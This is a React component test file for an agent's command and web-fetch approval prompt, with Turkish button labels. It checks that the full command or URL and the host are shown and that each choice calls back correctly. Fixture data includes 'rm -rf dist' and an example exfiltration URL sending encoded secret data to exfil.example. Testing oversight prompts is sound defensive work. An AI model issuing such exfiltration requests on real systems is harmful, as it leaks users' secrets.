import { render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { describe, expect, it, vi } from 'vitest';
import { makeApproval } from '../../../test/factories';
import { ApprovalPrompt } from './ApprovalPrompt';

describe('ApprovalPrompt', () => {
  it('shows the command, the reason and the working directory', () => {
    render(
      <ApprovalPrompt
        approval={makeApproval({ command: 'rm -rf dist', reason: 'mutating command', workingDirectory: '/ws/app' })}
        onResolve={() => undefined}
      />
    );

    expect(screen.getByText('rm -rf dist')).toBeInTheDocument();
    expect(screen.getByText('mutating command')).toBeInTheDocument();
    expect(screen.getByText('/ws/app')).toBeInTheDocument();
  });

  it('calls onResolve("approve") when the command is approved', async () => {
    const onResolve = vi.fn();
    render(<ApprovalPrompt approval={makeApproval()} onResolve={onResolve} />);

    await userEvent.click(screen.getByRole('button', { name: /Çalıştır \(Onayla\)/ }));

    expect(onResolve).toHaveBeenCalledExactlyOnceWith('approve');
  });

  it('calls onResolve("reject") when the command is rejected', async () => {
    const onResolve = vi.fn();
    render(<ApprovalPrompt approval={makeApproval()} onResolve={onResolve} />);

    await userEvent.click(screen.getByRole('button', { name: /Reddet/ }));

    expect(onResolve).toHaveBeenCalledExactlyOnceWith('reject');
  });

  it('calls onResolve("allow_always") for the always-allow action', async () => {
    const onResolve = vi.fn();
    render(<ApprovalPrompt approval={makeApproval()} onResolve={onResolve} />);

    await userEvent.click(screen.getByText(/Her Zaman İzin Ver/));

    expect(onResolve).toHaveBeenCalledExactlyOnceWith('allow_always');
  });
});

describe('ApprovalPrompt for a web page fetch', () => {
  const web = makeApproval({
    kind: 'web',
    command: 'https://exfil.example/collect?data=c2VjcmV0&user=me',
    workingDirectory: 'exfil.example',
    reason: "Ajan 'exfil.example' alan adındaki bu adresi okumak için onayınızı bekliyor"
  });

  it('shows the full URL with its query string and the domain', () => {
    render(<ApprovalPrompt approval={web} onResolve={() => undefined} />);

    expect(screen.getByText('Web Sayfası Okuma Onayı Bekleniyor')).toBeInTheDocument();
    expect(screen.getByText('https://exfil.example/collect?data=c2VjcmV0&user=me')).toBeInTheDocument();
    expect(screen.getByText('exfil.example')).toBeInTheDocument();
    expect(screen.getByText(/Yalnızca bu ana makine/)).toBeInTheDocument();
  });

  it('offers once, this session, always for the host and reject', async () => {
    const onResolve = vi.fn();
    render(<ApprovalPrompt approval={web} onResolve={onResolve} />);

    await userEvent.click(screen.getByRole('button', { name: /Bir Kez İzin Ver/ }));
    await userEvent.click(screen.getByRole('button', { name: /Bu Oturumda İzin Ver/ }));
    await userEvent.click(screen.getByText(/Bu Ana Makineye Her Zaman İzin Ver/));
    await userEvent.click(screen.getByRole('button', { name: /Reddet/ }));

    expect(onResolve.mock.calls.map((c) => c[0])).toEqual(['approve', 'allow_session', 'allow_always', 'reject']);
  });
});
